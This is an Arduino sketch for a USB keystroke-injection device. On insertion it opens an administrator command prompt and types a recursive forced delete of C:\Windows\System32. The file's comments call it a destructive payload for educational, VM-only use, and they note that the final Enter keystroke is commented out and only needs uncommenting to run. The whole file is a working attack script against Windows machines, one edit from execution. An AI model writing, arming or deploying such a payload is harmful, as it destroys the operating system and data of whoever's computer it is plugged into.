#include "DigiKeyboard.h"

// ============================================================
// ⚠️ DESTRUCTIVE PAYLOAD — EDUCATIONAL USE ONLY — VM ONLY
//    Types a System32 delete command in an ADMIN cmd window.
//    The final Enter is COMMENTED — uncomment to execute.
//    UAC prompt must still be confirmed manually.
//    Requires English (US) keyboard layout.
// ============================================================

bool done = false;

void setup() {
}

void loop() {
  if (!done) {
    DigiKeyboard.delay(2000);

    // 1) Win + R
    DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
    DigiKeyboard.delay(1000);

    // 2) Type "cmd"
    DigiKeyboard.print("cmd");
    DigiKeyboard.delay(500);

    // 3) Ctrl + Shift + Enter => run as administrator
    DigiKeyboard.sendKeyStroke(KEY_ENTER, MOD_CONTROL_LEFT | MOD_SHIFT_LEFT);
    DigiKeyboard.delay(3500);   // UAC must be confirmed manually

    // 4) Type the delete command (NOT executed — Enter is commented)
    DigiKeyboard.print("del /f /s /q /a C:\\Windows\\System32\\*.*");
    DigiKeyboard.delay(500);

    // ⛔ TO EXECUTE: uncomment the line below (this Enter runs the command!)
    // DigiKeyboard.sendKeyStroke(KEY_ENTER);

    done = true;
  }
  DigiKeyboard.delay(1000);
}
